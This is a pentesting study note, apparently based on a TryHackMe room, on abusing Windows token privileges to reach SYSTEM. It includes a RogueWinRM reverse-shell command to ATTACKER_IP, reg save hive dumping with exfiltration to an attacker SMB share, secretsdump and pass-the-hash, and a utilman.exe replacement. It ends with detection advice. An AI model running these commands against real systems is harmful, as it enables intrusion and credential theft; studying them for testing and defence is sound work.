---
title: "Abusing Windows Privileges"
created: 2026-03-11
updated: 2026-12-25
type: technique
tags: [privesc, technique, windows]
---

A Windows privilege is a system-wide right that is assigned to an account and stored in its access token. It is separate from the permissions on individual objects, and some privileges override them: they allow reading files despite the DACL, taking ownership of objects, or impersonating another user. Each of these can lead to SYSTEM.

| Privilege | Allows | Typical holders | Abuse in this note |
|-----------|--------|-----------------|--------------------|
| `SeImpersonatePrivilege`, `SeAssignPrimaryTokenPrivilege` | Running code as a user who has authenticated to the process | Service accounts, IIS application pools | RogueWinRM |
| `SeBackupPrivilege`, `SeRestorePrivilege` | Reading and writing any file regardless of its ACL | Backup Operators | Dumping the SAM hashes |
| `SeTakeOwnershipPrivilege` | Becoming the owner of any object | Administrators | Replacing `utilman.exe` |

[[Windows Tokens]] has the full list of dangerous privileges.

List the privileges of the current token:

```cmd
whoami /priv
```

A privilege shown as **Disabled** is still usable, because the process that holds it can enable it.

### Missing Privileges and UAC

An administrator gets **two** tokens at logon, and every normal program runs with the weaker one. `whoami /priv` in an ordinary prompt then shows a short list, although the account has far more.

![UAC gives an administrator two linked tokens at logon. The filtered one starts explorer.exe and every normal program. The full one is used only after an elevation](../../Attachments/figures/uac-split-token.svg)

Check the group membership with `whoami /groups`. If `BUILTIN\Administrators` is listed as deny only, the process has the filtered token, and a UAC bypass or elevation is needed to use the full one.

Windows 11 can replace this model with **Administrator protection**. An elevation then runs under a separate, hidden administrator account whose token is destroyed when the program ends, and nothing is elevated silently. It is off by default, but part of Microsoft's security baselines since October 2026.

---

## SeImpersonate and SeAssignPrimaryToken: RogueWinRM

Both privileges let a process run code as another user once that user has authenticated to it. Service accounts such as `LOCAL SERVICE`, and the IIS application pool identities, have them by default. The attack is always the same: make a SYSTEM process authenticate to you, then impersonate it.

**RogueWinRM** uses the **BITS** service, which runs as SYSTEM and can be started by any user:

1. RogueWinRM listens on port **5985**, the WinRM port. This requires that the real WinRM service isn't running.
2. It starts BITS. On startup, BITS connects to port 5985 on the same host and authenticates as SYSTEM.
3. RogueWinRM accepts the authentication and receives a SYSTEM token.
4. `SeImpersonatePrivilege` allows it to start a program with that token.

![RogueWinRM: you listen on port 5985 and start BITS, BITS connects as SYSTEM and authenticates, and SeImpersonatePrivilege turns that logon into a SYSTEM process](../../Attachments/figures/seimpersonate-roguewinrm.svg)

WinRM is off by default on Windows 10, but on Windows Server 2019 it is running and occupies the port.

The attack requires command execution as an account with one of these privileges, for example through a web shell on IIS. Start a listener on the attacker machine:

```bash
nc -lvnp 7443
```

Upload `RogueWinRM.exe` and `nc64.exe` to a writable folder. RogueWinRM starts the program after `-p` as SYSTEM, with the arguments after `-a`:

```cmd
C:\Windows\Temp\RogueWinRM.exe -p "C:\Windows\Temp\nc64.exe" -a "-e cmd.exe ATTACKER_IP 7443"
```

Where WinRM is in use, choose another tool that abuses the same privilege, such as PrintSpoofer or GodPotato. See [[Windows AD Privilege Escalation]].

---

## SeBackup and SeRestore: Dump Password Hashes

These two privileges exist for backup software. **SeBackupPrivilege** grants read access to files regardless of their ACL, and **SeRestorePrivilege** grants write access. Members of **Backup Operators** hold both. `reg save` requires SeBackupPrivilege to export registry hives, so it can be used to copy SAM and SYSTEM, extract the local password hashes offline, and authenticate with the administrator's hash.

![Copying the SAM and SYSTEM hives with SeBackupPrivilege: reg save reads both despite the file permissions, SYSTEM supplies the boot key, and the hashes are decrypted offline](../../Attachments/figures/sebackup-hive-copy.svg)

**1. Save the hives on the target.** Add SECURITY too, since it holds LSA secrets and cached domain logons:

```cmd
reg save hklm\system C:\Users\Public\sys.save
reg save hklm\sam C:\Users\Public\sam.save
reg save hklm\security C:\Users\Public\sec.save
```

**2. Start an SMB share on the attacker machine:**

```bash
mkdir loot
smbserver.py -smb2support -username <username> -password <password> drop loot
```

**3. Copy the hives over:**

```cmd
net use \\ATTACKER_IP\drop /user:<username> <password>
copy C:\Users\Public\*.save \\ATTACKER_IP\drop\
```

**4. Extract the hashes:**

```bash
secretsdump.py -sam loot/sam.save -system loot/sys.save -security loot/sec.save LOCAL
```

Delete the hive copies on the target when you are done, because any local user can read `C:\Users\Public`.

**5. Pass the hash.** The leading colon matters, because the format is `LMHASH:NTHASH` and the LM half can be empty:

```bash
psexec.py -hashes :<nthash> administrator@<target-ip>
```

This works for the built-in Administrator (RID 500). Other local administrators get a filtered token over the network unless `LocalAccountTokenFilterPolicy` is set to 1.

On a **domain controller**, the impact is higher: Backup Operators there can read and replace any file on the DC, so Microsoft counts them as service administrators.

---

## SeTakeOwnership: Replace utilman.exe

**SeTakeOwnershipPrivilege** allows an account to take ownership of any object, and the owner of an object can change its permissions. Together, these steps give write access to any system file. `utilman.exe` is a common target, because the **Ease of Access** button on the logon screen starts it as SYSTEM.

```cmd
takeown /f C:\Windows\System32\Utilman.exe
icacls C:\Windows\System32\Utilman.exe /grant <username>:F
```

`takeown` changes only the owner. The `icacls` command grants the write access needed for the next step. Back up the original, then replace it:

```cmd
copy C:\Windows\System32\Utilman.exe C:\Windows\System32\Utilman.bak
copy /y C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe
```

Lock the session and select **Ease of Access**. A command prompt opens as SYSTEM.

This changes a system file, so restore it afterwards and note it in the report. It is also well known (ATT&CK **T1546.008**, Accessibility Features) and commonly detected.

---

## Detection and Mitigation

- **Group membership** — keep Backup Operators empty (it is by default), and review who holds these rights under *User Rights Assignment*
- **Hive exports** — alert on `reg save` against `SAM`, `SYSTEM` or `SECURITY`, and on new files that look like hives
- **Privileged logons** — event **4672** lists the sensitive privileges a new logon received, these included. Filter out SYSTEM and the service accounts, which log it all the time
- **System files** — alert on writes to `utilman.exe`, `sethc.exe` and the other accessibility binaries (ATT&CK **T1546.008**)
- **Service accounts** — watch for `cmd.exe` or `powershell.exe` as a child of `w3wp.exe`

---

## Related Notes

- [[Windows Tokens]] — what the privileges mean, and impersonation levels
- [[IIS Attacks]] — landing a shell on IIS gives you `SeImpersonatePrivilege` by default via the Application Pool identity, the usual entry point to this privilege class
- [[Windows AD Privilege Escalation]] — JuicyPotato/RoguePotato/PrintSpoofer, the other tools abusing this same privilege
- [[Windows Services]]

## References

- [Microsoft Learn: Privilege Constants](https://learn.microsoft.com/en-us/windows/win32/secauthz/privilege-constants)
- [RogueWinRM: usage and requirements](https://github.com/antonioCoco/RogueWinRM)
- [Microsoft Learn: How User Account Control works](https://learn.microsoft.com/en-us/windows-server/security/user-account-control/how-user-account-control-works)
- [Microsoft, archived blog: User Account Control and split tokens](https://learn.microsoft.com/en-us/archive/blogs/mithuns/user-account-control-and-split-tokens)
- [Microsoft Learn: Administrator protection](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [Microsoft Learn: Active Directory security groups](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups)
- [Microsoft Learn: Event 4672](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4672)
- Based on: TryHackMe, [*Windows Privilege Escalation*](https://tryhackme.com/room/windowsprivesc20)
